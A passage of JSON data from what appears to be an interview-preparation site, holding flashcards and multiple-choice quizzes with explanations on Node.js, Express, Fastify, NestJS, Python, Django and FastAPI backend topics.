arguments","<code>execFile</code> or <code>spawn</code> with an array"],["Answer for a long job","202 Accepted with a job id"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-express","h":"HTTP servers: Express, Fastify and NestJS","cards":[["Mark of an Express error handler","Four parameters: <code>err, req, res, next</code>"],["NestJS step for validation","Pipes"],["NestJS step for access","Guards"]],"viz":"ndmw","iq":[0,0,0,0,0,0]},{"k":"","id":"nd-rest","h":"REST API design and validation","cards":[["Created successfully","201 with <code>Location</code>"],["Too many requests","429, ideally with <code>Retry-After</code>"],["Safe retry of a POST","<code>Idempotency-Key</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-auth","h":"Authentication: passwords, sessions and JWT","cards":[["Recommended password hash","Argon2id"],["Compare secrets without leaking time","<code>timingSafeEqual</code>"],["A JWT is signed, not…","Encrypted"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-db","h":"Databases: pools, transactions and N+1","cards":[["Give a connection back","<code>client.release()</code> in <code>finally</code>"],["See how a query runs","<code>EXPLAIN ANALYZE</code>"],["Optimistic locking uses…","A version column in the <code>WHERE</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-cache","h":"Caching, queues and rate limiting","cards":[["Header with 429","<code>Retry-After</code>"],["Where failing jobs end up","A dead letter queue"],["Allows bursts with a steady average","Token bucket"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"nd-security","h":"Securing a Node.js API","cards":[["Reading ../../.env through a parameter","Path traversal"],["Server fetches an attacker's URL","SSRF"],["Limit what a Node process may do","<code>--permission</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-testing","h":"Testing Node.js APIs","cards":[["Built-in test command","<code>node --test</code>"],["Real database in a container for tests","Testcontainers"],["What to mock","Things you don't own: payment, email, time"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-prod","h":"Running Node.js in production","cards":[["Signal before a container is stopped","<code>SIGTERM</code>"],["Data that follows async calls","<code>AsyncLocalStorage</code>"],["Record a CPU profile","<code>node --cpu-prof</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-output","h":"Predict the output: Node.js","cards":[["What require() returns","<code>module.exports</code>"],["Keeps an async error inside try","<code>return await</code>"],["After the poll phase comes…","The check phase, with <code>setImmediate</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-machine","h":"Coding round: LRU cache and other classics","cards":[["Oldest key of a Map","<code>map.keys().next().value</code>"],["Random part in a retry delay","Jitter"],["Textbook structure for an LRU","Hash map and doubly linked list"]],"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"Which of these runs first after the script finishes?","o":["setImmediate","setTimeout(fn, 0)","process.nextTick","A resolved promise's then"],"a":2,"e":"The nextTick queue is emptied before the promise queue, in CommonJS files and in callbacks."},{"q":"Inside an fs.readFile callback you start setTimeout(0) and setImmediate. Which runs first?","o":["setTimeout","setImmediate","It's random","Whichever was written first"],"a":1,"e":"The check phase comes right after poll. Timers wait for the next round."},{"q":"What uses libuv's thread pool?","o":["Every network socket","fs calls, dns.lookup and crypto.scrypt","setTimeout","All promises"],"a":1,"e":"Sockets are handled by the operating system without pool threads."},{"q":"An endpoint resizes images and all other requests become slow. What helps?","o":["More async functions","Promise.all","Worker threads or a separate job queue","A bigger connection pool"],"a":2,"e":"Calculations block the event loop. async alone doesn't move them anywhere."},{"q":"What does stream.pipeline do that pipe doesn't?","o":["Compresses the data","Forwards errors and closes every stream","Reads faster","Ignores backpressure"],"a":1,"e":"With pipe, an error in one stream can leave the others open."},{"q":"write() returns false. What does it mean?","o":["The write failed","The stream is closed","The buffer is full, wait for drain","The data was empty"],"a":2,"e":"That's backpressure. The data was accepted, but you should pause."},{"q":"A middleware doesn't answer and doesn't call next(). What happens?","o":["Express answers 500","Express answers 404","The next one runs anyway","The request hangs"],"a":3,"e":"Nothing moves the request on."},{"q":"How does Express recognise an error handler?","o":["By its name","By its four parameters","By app.error()","By its position alone"],"a":1,"e":"(err, req, res, next). Leave one out, and it's normal middleware."},{"q":"Which status code fits a signed-in user who isn't allowed to do this?","o":["400","401","403","409"],"a":2,"e":"401 means you haven't proved who you are."},{"q":"A client retries POST /payments after a timeout. How do you avoid charging twice?","o":["Use PUT","Answer faster","Store an idempotency key with the result","Disable retries"],"a":2,"e":"The second request with the same key gets the first answer."},{"q":"How should passwords be stored?","o":["Encrypted with AES","SHA-256 with a salt","With a slow hash such as argon2id or scrypt","In a JWT"],"a":2,"e":"A fast hash lets an attacker try billions of guesses per second."},{"q":"A user with a 1-hour JWT is blocked. When do they lose access without extra work?","o":["Immediately","When the token expires","At the next restart","Never"],"a":1,"e":"A JWT stays valid until it expires, unless you check a list on each request."},{"q":"The code loads 50 orders, then each order's customer in a loop. What is this called?","o":["A deadlock","A cache stampede","The N+1 problem","Backpressure"],"a":2,"e":"Use a join, or load all customers with one query."},{"q":"await a(); await b(); are independent and take 1 second each. How do you make it 1 second?","o":["Use then","await Promise.all([a(), b()])","Use nextTick","Put them in a try"],"a":1,"e":"Start both, then wait for both."},{"q":"What does items.forEach(async i => await save(i)) do?","o":["Saves one after another","Starts all saves and doesn't wait","Saves only the first","Throws an error"],"a":1,"e":"forEach ignores the returned promises. Use for...of or Promise.all."},{"q":"In CommonJS, exports = { add } exports…","o":["nothing new","add","add as default","an error"],"a":0,"e":"It only changes the local variable. Assign to module.exports."},{"q":"What should happen on SIGTERM?","o":["process.exit(0) at once","Nothing","Restart the server","Stop taking requests, finish the open ones, close the database, exit"],"a":3,"e":"That's a graceful shutdown, so a deploy loses no requests."},{"q":"Two server processes each keep a rate limit in memory. What's wrong?","o":["Nothing","Each counts only its own requests","The limit is shared","Memory is copied"],"a":1,"e":"Keep the counter in a shared store such as Redis."}],"id":"nodejs","title":"Node.js","meta":"Event loop, streams, APIs, auth, production","lead":"Node.js for backend interviews: how the event loop and thread pool really work, streams, Express, REST design, authentication, databases, caching, security, testing, output questions and coding rounds."},{"n":19,"secs":[{"k":"","id":"ex-app","h":"Express basics: routing, requests and responses","cards":[["Read ?page=2 in Express","<code>req.query.page</code>, a string"],["Named wildcard in Express 5","<code>/files/*path</code>"],["Status and header for a created resource","201 and <code>Location</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ex-middleware","h":"Writing your own middleware","cards":[["Skip to the error handler","<code>next(err)</code>"],["Data that lives for one request","<code>res.locals</code> or <code>req</code>"],["Event when a response is fully sent","<code>finish</code>"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"ex-errors","h":"Errors and validation in Express","cards":[["Can you still change the status?","Only while <code>res.headersSent</code> is false"],["Where the error handler goes","After all routes and the 404"],["Validate without throwing in Zod","<code>safeParse</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"ex-security","h":"Cookies, CORS and secure defaults","cards":[["Cookie options for a session","<code>httpOnly</code>, <code>secure</code>, <code>sameSite: 'lax'</code>"],["Request a browser sends before a cross-origin PUT","An OPTIONS preflight"],["Package for security headers","<code>helmet</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"ex-structure","h":"Structure and testing of an Express app","cards":[["Test HTTP routes without opening a port yourself","<code>supertest</code>"],["Where the business rules live","In the service"],["Who calls <code>app.listen</code>","<code>server.js</code> only"]],"iq":[0,0,0,0]},{"k":"","id":"fs-core","h":"Fastify: schemas, hooks and plugins","cards":[["Test a route in Fastify","<code>app.inject()</code>"],["Share a plugin's decorators with the parent","<code>fastify-plugin</code>"],["Status for a failed schema in Fastify","400"]],"iq":[0,0,0,0,0]},{"k":"","id":"ex-output","h":"What does this server answer?","cards":[["Full URL inside a mounted router","<code>req.originalUrl</code>"],["<code>'1' + '2'</code> from a query","<code>'12'</code>"]],"iq":[0,0,0,0]}],"quiz":[{"q":"What type is req.query.page for /items?page=2?","o":["Number","String","Array","Boolean"],"a":1,"e":"Query values are strings, or arrays when a name appears twice."},{"q":"Which path matches /files/a/b in Express 5?","o":["/files/*","/files/**","'/files/*path'","/files/:path?"],"a":2,"e":"Wildcards need a name in version 5."},{"q":"app.use('/api', fn) is called for…","o":["only GET /api","only /api exactly","every method and path under /api","only POST"],"a":2,"e":"app.use matches the start of the path."},{"q":"A handler calls next() and then res.send(), and the next function also answers. What happens?","o":["Both are sent","An error: headers already sent","The second wins","Nothing"],"a":1,"e":"A request gets exactly one response."},{"q":"What does next(err) do?","o":["Skips to the error handlers","Ends the process","Calls the next route","Logs only"],"a":0,"e":"Normal middleware in between is skipped."},{"q":"An error handler has only three parameters. What happens on an error?","o":["It's called anyway","It throws","It's skipped","The app stops"],"a":2,"e":"Express recognises error handlers by four parameters."},{"q":"Why check res.headersSent in an error handler?","o":["For speed","The status can't change once the response has started","To add CORS","To detect HTTP/2"],"a":1,"e":"Pass the error on, so that Express closes the connection."},{"q":"Where is express.json() registered?","o":["After the routes","In the error handler","Before the routes that read the body","It isn't needed"],"a":2,"e":"Otherwise req.body is undefined."},{"q":"What does trust proxy change?","o":["It enables HTTPS","Where req.ip and the protocol are read from","The body limit","The CORS origin"],"a":1,"e":"They're then taken from the proxy's headers."},{"q":"Which header must go with a response that depends on the origin?","o":["ETag","Accept","Vary: Origin","Host"],"a":2,"e":"Otherwise a cache mixes up the answers."},{"q":"Why separate app.js and server.js?","o":["Express requires it","It's faster","Tests can import the app without opening a port","For TypeScript"],"a":2,"e":"The server file listens."},{"q":"In Fastify, a field isn't listed in the response schema. The client…","o":["doesn't receive it","gets null","gets an error","receives it anyway"],"a":0,"e":"The schema decides what's written."},{"q":"A hook registered inside a Fastify plugin runs for…","o":["all routes","no routes","routes in this plugin and its children","GET routes only"],"a":2,"e":"That's encapsulation."},{"q":"How do you test a Fastify route without a port?","o":["fetch","app.inject()","supertest only","app.listen(0)"],"a":1,"e":"It runs the request in memory."}],"id":"express","title":"Express and Fastify","meta":"Routing, middleware, errors, security, testing","lead":"Express 5 for interviews: routing, writing middleware, one place for errors, cookies and CORS, a structure you can test, and what Fastify does differently."},{"n":20,"secs":[{"k":"","id":"ns-modules","h":"Modules, controllers and providers","cards":[["Make a service usable in other modules","<code>exports</code> in its module"],["Turn a path parameter into a number","<code>ParseIntPipe</code>"],["Default HTTP layer of NestJS","Express"]],"iq":[0,0,0,0,0]},{"k":"","id":"ns-di","h":"Dependency injection, scopes and custom providers","cards":[["Inject by a custom token","<code>@Inject(TOKEN)</code>"],["Provider that needs async setup","<code>useFactory</code>"],["Break a circular dependency quickly","<code>forwardRef</code>"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"ns-pipeline","h":"The request lifecycle: guards, pipes and interceptors","cards":[["Order after middleware","Guards, interceptors, pipes, controller"],["Global guard with injection","<code>APP_GUARD</code>"],["Knows the handler and its metadata","<code>ExecutionContext</code>"]],"viz":"nestflow","iq":[0,0,0,0,0]},{"k":"","id":"ns-validation","h":"Validation: pipes, DTOs and schemas","cards":[["Convert and check a path id","<code>ParseIntPipe</code>"],["Validate nested objects with class-validator","<code>@ValidateNested()</code> and <code>@Type()</code>"],["Pipe for Zod schemas in NestJS 12","<code>StandardSchemaValidationPipe</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"ns-auth","h":"Guards, roles and JWT","cards":[["Read metadata in a guard","<code>Reflector</code>"],["Make your own <code>@CurrentUser()</code>","<code>createParamDecorator</code>"],["Error for a missing token","<code>UnauthorizedException</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"ns-interceptors","h":"Interceptors and exception filters","cards":[["Change the response in an interceptor","<code>map</code>"],["Catch every error type","<code>@Catch()</code> with no arguments"],["Register a filter for the whole app with injection","<code>APP_FILTER</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"ns-data","h":"Configuration, databases and dynamic modules","cards":[["Read a setting that must exist","<code>config.getOrThrow('KEY')</code>"],["Danger of <code>synchronize: true</code>","It can drop columns"],["Hook for opening a connection","<code>onModuleInit</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"ns-micro","h":"Queues, events and microservices","cards":[["Send and wait for an answer","<code>client.send()</code>"],["Send without waiting","<code>client.emit()</code>"],["Event and data saved together","The outbox pattern"]],"iq":[0,0,0,0,0]},{"k":"","id":"ns-testing","h":"Testing NestJS","cards":[["Replace a service in the real module","<code>overrideProvider(X).useValue(y)</code>"],["Get a request-scoped provider in a test","<code>await ref.resolve(X)</code>"],["End of every HTTP test file","<code>await app.close()</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"Which order is right?","o":["Guard, middleware, pipe, interceptor","Pipe, guard, interceptor, controller","Middleware, guard, interceptor, pipe","Interceptor, guard, pipe, filter"],"a":2,"e":"Who may enter comes before what they bring."},{"q":"A provider from another module can't be resolved. What's missing most likely?","o":["A decorator","exports there or imports here","A guard","forwardRef"],"a":1,"e":"Providers are private to their module."},{"q":"How many instances of a default-scoped service exist?","o":["One per request","One per controller","One per app","One per module"],"a":2,"e":"As long as it's provided in one module only."},{"q":"What do you use to inject something described by an interface?","o":["The interface","A token with @Inject","A guard","useGlobalPipes"],"a":1,"e":"Interfaces don't exist at runtime."},{"q":"A guard returns false. The client gets…","o":["400","401","403","500"],"a":2,"e":"For 401 throw UnauthorizedException."},{"q":"What does whitelist: true do in ValidationPipe?","o":["Allows listed IPs","Removes fields without validation decorators","Refuses unknown routes","Trims text"],"a":1,"e":"forbidNonWhitelisted turns it into an error."},{"q":"Which can change the value a handler returns?","o":["Guard","Pipe","Middleware","Interceptor"],"a":3,"e":"With map on next.handle()."},{"q":"How do you register a global guard that needs injection?","o":["app.useGlobalGuards(new G())","A provider with APP_GUARD","@Global()","forRoot"],"a":1,"e":"Nest then creates it."},{"q":"@Body({ schema }) is set in NestJS 12, but wrong input gets through. Why?","o":["Zod isn't supported","POST isn't checked","StandardSchemaValidationPipe isn't registered","The type is missing"],"a":2,"e":"The decorator only attaches the schema."},{"q":"When do you need forRootAsync?","o":["For async controllers","When options depend on another provider","For testing","For microservices"],"a":1,"e":"Its factory can inject ConfigService, for example."},{"q":"What does @EventPattern expect back?","o":["A promise","An Observable","Nothing","A status code"],"a":2,"e":"Events don't have an answer."},{"q":"A queue job runs twice after a crash. How should it be written?","o":["With a lock file","So that repeating it is safe","With a longer timeout","As a guard"],"a":1,"e":"At-least-once delivery is normal for queues."},{"q":"How do you replace MailService in an integration test?","o":["Delete its file","jest.mock only","overrideProvider(MailService).useValue(fake)","useGlobalPipes"],"a":2,"e":"Call it before compile()."},{"q":"Request scope on a service means…","o":["faster requests","its consumers are created per request too","one instance per app","it's private"],"a":1,"e":"The scope spreads upwards."}],"id":"nestjs","title":"NestJS","meta":"Modules, DI, guards, pipes, microservices","lead":"NestJS from modules and dependency injection to the request lifecycle, validation, role guards, queues and testing. Updated for NestJS 12."},{"n":21,"secs":[{"k":"","id":"py-basics","h":"Names, objects and mutability","cards":[["When are default arguments evaluated?","Once, when <code>def</code> runs"],["Test for None","<code>x is None</code>"],["Copy all levels","<code>copy.deepcopy()</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-collections","h":"Lists, dicts, sets and comprehensions","cards":[["Queue with fast operations at both ends","<code>collections.deque</code>"],["Count items","<code>Counter(items)</code>"],["Merge two dicts","<code>a | b</code>, the right side wins"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-functions","h":"Functions, scope and closures","cards":[["Change a variable of the enclosing function","<code>nonlocal</code>"],["Fix arguments in advance","<code>functools.partial</code>"],["Only-by-name parameters come after…","<code>*</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-oop","h":"Classes, inheritance and dataclasses","cards":[["Default list in a dataclass","<code>field(default_factory=list)</code>"],["Structural typing in Python","<code>typing.Protocol</code>"],["Creates the object before __init__","<code>__new__</code>"]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"py-decorators","h":"Decorators","cards":[["Keeps the name and docstring","<code>functools.wraps(func)</code>"],["Cache results by arguments","<code>@functools.cache</code> or <code>@lru_cache</code>"],["When does the body of a decorator run?","When the function is defined"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-iter","h":"Iterators and generators","cards":[["Signal that an iterator is finished","<code>StopIteration</code>"],["First n items of an iterator","<code>itertools.islice(it, n)</code>"],["Split into groups of n (3.12+)","<code>itertools.batched(items, n)</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-errors","h":"Exceptions and context managers","cards":[["Runs only without an exception","<code>else</code>"],["Ignore one kind of error on purpose","<code>contextlib.suppress(...)</code>"],["Keep the original error","<code>raise New() from err</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-typing","h":"Type hints and Pydantic","cards":[["Optional value","<code>str | None</code>"],["Type checkers","mypy, Pyright"],["Create a Pydantic model from a dict","<code>Model.model_validate(data)</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-memory","h":"How Python runs: bytecode, memory and speed","cards":[["Find where memory is allocated","<code>tracemalloc</code>"],["Profile functions","<code>cProfile</code>"],["Refer to an object without keeping it alive","<code>weakref.ref(obj)</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-gil","h":"The GIL, threads and processes","cards":[["Pool for CPU-heavy work","<code>ProcessPoolExecutor</code>"],["Safe way to pass data between threads","<code>queue.Queue</code>"],["Official build without a GIL","The free-threaded build"]],"viz":"pygil","iq":[0,0,0,0,0,0]},{"k":"","id":"py-async","h":"asyncio","cards":[["Run a blocking function from async code","<code>await asyncio.to_thread(fn)</code>"],["Limit parallel work","<code>asyncio.Semaphore(n)</code>"],["Start an async program","<code>asyncio.run(main())</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-web","h":"FastAPI, Django and Flask","cards":[["Async server interface","ASGI"],["Inject a database session in FastAPI","<code>Depends(get_db)</code>"],["Where FastAPI shows its docs","<code>/docs</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"py-db","h":"Databases with SQLAlchemy and the Django ORM","cards":[["Django: update a value in the database","<code>F(\"stock\") - 1</code>"],["Lock rows in Django","<code>select_for_update()</code> in <code>atomic()</code>"],["Eager loading in SQLAlchemy","<code>selectinload</code> or <code>joinedload</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-testing","h":"Testing with pytest","cards":[["File for shared fixtures","<code>conftest.py</code>"],["Check that an error is raised","<code>with pytest.raises(ValueError):</code>"],["Re-run only failed tests","<code>pytest --lf</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-prod","h":"Packaging, Celery and production","cards":[["Install exactly the lockfile with uv","<code>uv sync --locked</code>"],["Scheduled jobs in Celery","Celery Beat"],["Log an error with its traceback","<code>logger.exception(\"…\")</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"py-output","h":"Predict the output: Python","cards":[["bool is a subclass of…","<code>int</code>"],["Result of all([])","<code>True</code>"],["Modifies a list in place","<code>+=</code>, <code>append</code>, <code>sort</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"py-machine","h":"Coding round: problems and patterns","cards":[["Pattern for \"have I seen this?\"","A dict or set"],["heapq gives which heap?","A min-heap"],["Pattern for the longest valid range","Sliding window"]],"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"def f(x, items=[]): items.append(x); return items. What does the second call f(2) return after f(1)?","o":["[2]","[1, 2]","[1]","An error"],"a":1,"e":"The default list is created once, when the function is defined."},{"q":"What does is compare?","o":["Values","Types","Whether it's the same object","Hashes"],"a":2,"e":"Use == for values and is for None."},{"q":"Which of these can be a dictionary key?","o":["[1, 2]","{1, 2}","(1, 2)","{'a': 1}"],"a":2,"e":"Keys must be hashable. A tuple of numbers is."},{"q":"[f() for f in [lambda: i for i in range(3)]] gives…","o":["[0, 1, 2]","[2, 2, 2]","[0, 0, 0]","An error"],"a":1,"e":"The lambdas look up i when they're called. Bind it with lambda i=i: i."},{"q":"Which is the best way to keep the order and remove duplicates?","o":["list(set(items))","sorted(set(items))","list(dict.fromkeys(items))","items.unique()"],"a":2,"e":"Dicts keep insertion order. Sets don't."},{"q":"What does a function with yield return when you call it?","o":["The first value","A list","None","A generator, before any of its code runs"],"a":3,"e":"The body starts at the first next()."},{"q":"Why use functools.wraps in a decorator?","o":["It makes calls faster","It keeps the function's name and docstring","It allows arguments","It caches results"],"a":1,"e":"Without it, every decorated function is called wrapper."},{"q":"Four threads do pure calculations in standard Python on 4 cores. They take…","o":["a quarter of the time","about as long as one thread","half the time","no CPU"],"a":1,"e":"The GIL lets one thread run Python code at a time. Use processes."},{"q":"What do threads speed up in standard Python?","o":["Loops over numbers","Waiting for the network or files","Sorting","Regular expressions"],"a":1,"e":"A thread releases the GIL while it waits for I/O."},{"q":"time.sleep(5) is called inside an async endpoint. What happens?","o":["Only that request waits","Every request on that event loop waits","It raises an error","Python makes it async"],"a":1,"e":"Use await asyncio.sleep, or move blocking work to a thread."},{"q":"In FastAPI, where does a plain def endpoint run?","o":["On the event loop","In a thread pool","In a new process","In Celery"],"a":1,"e":"So blocking calls are fine there, and not in async def."},{"q":"A request body doesn't match the Pydantic model. What does FastAPI answer?","o":["400","404","422","500"],"a":2,"e":"The response lists each wrong field."},{"q":"Book.objects.all() and then book.author.name in a loop. What fixes the many queries?","o":["select_related('author')","prefetch_related('author__all')","order_by('author')","iterator()"],"a":0,"e":"author is a foreign key, so one join is enough."},{"q":"Where should you patch a function in a test?","o":["Where it's defined","Where it's used","In conftest.py","In sys.modules"],"a":1,"e":"from x import send creates a new name in your module. Patch that one."},{"q":"What does with guarantee?","o":["No exceptions happen","The cleanup runs, also after an exception","The code runs faster","The variable is deleted"],"a":1,"e":"__exit__ is always called."},{"q":"Do type hints stop a wrong type at runtime?","o":["Yes, always","Only for classes","No, unless a tool such as Pydantic checks","Only in Python 3.14 and later"],"a":2,"e":"mypy or Pyright checks them before the program runs."},{"q":"What does {1: 'a', True: 'b'} contain?","o":["Two entries","One entry: {1: 'b'}","One entry: {True: 'b'}","An error"],"a":1,"e":"1 == True with the same hash. The first key stays and the last value wins."},{"q":"What makes a with_for_update() query useful?","o":["It's faster","It skips the cache","It locks the row, so two buyers can't take the last ticket","It creates an index"],"a":2,"e":"The lock lasts until the transaction ends."}],"id":"python","title":"Python","meta":"Language core, decorators, GIL, asyncio","lead":"Python for backend interviews, from names and objects to decorators, generators, the GIL and asyncio, then FastAPI, Django, databases, pytest and production. Most lessons have code you can run in the page."},{"n":22,"secs":[{"k":"","id":"dj-request","h":"How Django handles a request","cards":[["Object or 404 in one line","<code>get_object_or_404</code>"],["Build a URL from its name","<code>reverse(\"name\", args=[…])</code>"],["First match or best match in URLs?","First match"]],"viz":"djreq","iq":[0,0,0,0,0],"play":1},{"k":"","id":"dj-models","h":"Models and migrations","cards":[["Default for a JSON list","<code>default=list</code>"],["Field for money","<code>DecimalField</code>"],["Extra data on a many-to-many relation","<code>through</code> model"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"dj-orm","h":"QuerySets: lazy queries, F, Q and N+1","cards":[["Add 1 in the database without a race","<code>update(n=F(\"n\") + 1)</code>"],["Fail a test that runs too many queries","<code>assertNumQueries</code>"],["Load one related object with a join","<code>select_related</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"dj-views","h":"Views, forms and templates","cards":[["Validated values of a form","<code>form.cleaned_data</code>"],["Rule across several fields","<code>clean()</code>"],["Prevent a double submit on reload","Redirect after POST"]],"iq":[0,0,0,0,0]},{"k":"","id":"dj-auth","h":"Users, permissions and security","cards":[["Get the active user model","<code>get_user_model()</code>"],["Check settings for production","<code>manage.py check --deploy</code>"],["Where the signed-in user's id is stored","In the session"]],"iq":[0,0,0,0,0]},{"k":"","id":"dj-drf","h":"REST framework: serializers and viewsets","cards":[["Extra endpoint on a viewset","<code>@action</code>"],["Check one field in a serializer","<code>validate_&lt;field&gt;</code>"],["Set the owner when creating","<code>perform_create</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"dj-drfauth","h":"REST framework: auth, permissions and pagination","cards":[["Read-only methods in DRF","<code>SAFE_METHODS</code>: GET, HEAD, OPTIONS"],["When object permissions are checked","In <code>get_object()</code>"],["Pagination for an endless feed","Cursor pagination"]],"iq":[0,0,0,0,0]},{"k":"","id":"dj-signals","h":"Signals, caching, async and background tasks","cards":[["Run code after a successful commit","<code>transaction.on_commit</code>"],["Get or calculate a cached value","<code>cache.get_or_set</code>"],["Async version of <code>get()</code>","<code>aget()</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"dj-testing","h":"Testing, admin and settings","cards":[["Test data once for the whole class","<code>setUpTestData</code>"],["Log in a DRF test client directly","<code>force_authenticate</code>"],["Gather static files for production","<code>collectstatic</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"In which order does middleware see the response?","o":["As listed","In reverse","Random","Only the first one sees it"],"a":1,"e":"It works like an onion."},{"q":"When does Order.objects.filter(paid=True) hit the database?","o":["Immediately","At import","When you use the result","On save"],"a":2,"e":"QuerySets are lazy."},{"q":"Which loads order.customer with a join?","o":["prefetch_related","select_related","annotate","defer"],"a":1,"e":"It's for a single related object."},{"q":"Two requests run order.total += 10 and save at once. How do you keep both changes?","o":["Use float","Save twice","update(total=F(\"total\") + 10)","Use a signal"],"a":2,"e":"The database calculates, so nothing is overwritten."},{"q":"A text field may be left empty in forms. What do you set?","o":["null=True","blank=True","default=None","unique=False"],"a":1,"e":"For text, an empty string is enough."},{"q":"Which on_delete refuses to delete a customer with orders?","o":["CASCADE","SET_NULL","PROTECT","DB_CASCADE"],"a":2,"e":"It raises ProtectedError."},{"q":"Why start with your own user model?","o":["It's faster","It's required for admin","Changing it later is very hard","For async"],"a":2,"e":"Many tables point to it."},{"q":"Where do you check a rule across two form fields?","o":["clean_<field>","clean()","save()","The template"],"a":1,"e":"It sees all cleaned values."},{"q":"Which sends no post_save signal?","o":["save()","create()","bulk_create()","get_or_create()"],"a":2,"e":"update() doesn't either."},{"q":"A task should start after an order is saved. Where do you enqueue it?","o":["In the model's __init__","Before save","In transaction.on_commit","In the template"],"a":2,"e":"Otherwise the worker may not find the order."},{"q":"What does DRF allow by default without any settings?","o":["Only staff","Signed-in users","Everyone","Nobody"],"a":2,"e":"The default permission is AllowAny."},{"q":"has_object_permission is never called for…","o":["lists","updates","deletes","single objects"],"a":0,"e":"It runs in get_object(). Filter lists in get_queryset."},{"q":"Where does a ModelViewSet set the owner of a new object?","o":["validate","perform_create","get_queryset","The router"],"a":1,"e":"Never take it from the request body."},{"q":"Which test class rolls back after every test?","o":["SimpleTestCase","TransactionTestCase","TestCase","LiveServerTestCase"],"a":2,"e":"Nothing is ever committed, so it's fast."}],"id":"django","title":"Django","meta":"ORM, views, security, REST framework","lead":"Django and Django REST framework for interviews: the request cycle, models and migrations, fast queries, forms, security, serializers, permissions, signals and testing."},{"n":23,"secs":[{"k":"","id":"fa-params","h":"Parameters, bodies and response models","cards":[["Hide the password in the answer","A separate output model"],["Declare a header parameter","<code>Annotated[str, Header()]</code>"],["Status for a value with the wrong type","422"]],"iq":[0,0,0,0,0]},{"k":"","id":"fa-pydantic","h":"Pydantic in depth","cards":[["Model to dictionary in version 2","<code>model_dump()</code>"],["Create a model from an ORM object","<code>from_attributes=True</code>"],["Refuse unknown fields","<code>extra=\"forbid\"</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"fa-depends","h":"Dependencies","cards":[["Cleanup in a dependency","After <code>yield</code>, in <code>finally</code>"],["Replace a dependency in tests","<code>app.dependency_overrides</code>"],["Check for all routes of a router","<code>APIRouter(dependencies=[…])</code>"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"fa-async","h":"Async, lifespan and background work","cards":[["Call blocking code from an async endpoint","<code>run_in_threadpool</code>"],["Create shared resources at startup","<code>lifespan</code>"],["Default size of the thread pool","40 threads"]],"iq":[0,0,0,0,0]},{"k":"","id":"fa-auth","h":"Authentication with OAuth2 and JWT","cards":[["401 or 403 for an expired token?","401"],["Login form type in OAuth2","Form data, not JSON"],["Hash for passwords","Argon2 or bcrypt"]],"iq":[0,0,0,0,0]},{"k":"","id":"fa-db","h":"Databases with SQLAlchemy","cards":[["Session per request","A dependency with <code>yield</code>"],["Load a list relation in advance","<code>selectinload</code>"],["Migration tool for SQLAlchemy","Alembic"]],"iq":[0,0,0,0,0]},{"k":"","id":"fa-structure","h":"Routers, errors, middleware and testing","cards":[["Group routes under a prefix","<code>APIRouter(prefix=\"/orders\")</code>"],["Turn your own exception into a response","<code>@app.exception_handler</code>"],["Send data piece by piece","<code>StreamingResponse</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"A parameter of type int isn't in the path. Where does FastAPI look?","o":["The body","The query","A header","A cookie"],"a":1,"e":"Simple types are query parameters."},{"q":"How do you keep the password hash out of the response?","o":["Delete it by hand","A response model without that field","A middleware","async def"],"a":1,"e":"The output is filtered by the model."},{"q":"Which status does a wrong type in the body give?","o":["400","404","422","500"],"a":2,"e":"With a list of all errors."},{"q":"What does exclude_unset=True give you for PATCH?","o":["Only null fields","Only the fields the client sent","Only required fields","All fields"],"a":1,"e":"So the others aren't overwritten."},{"q":"name: str | None without a default is…","o":["optional","required, but may be null","always None","invalid"],"a":1,"e":"Add = None to make it optional."},{"q":"What's the Pydantic 2 name for .dict()?","o":["to_dict()","json()","model_dump()","dump()"],"a":2,"e":"parse_obj became model_validate."},{"q":"Where does cleanup code go in a dependency?","o":["In middleware","After yield, in finally","In the endpoint","In lifespan"],"a":1,"e":"It runs after the request, also on errors."},{"q":"time.sleep(3) inside async def…","o":["blocks only this request","blocks every request in the process","is awaited automatically","raises an error"],"a":1,"e":"Use asyncio.sleep, or declare the endpoint with def."},{"q":"Where does a plain def endpoint run?","o":["On the event 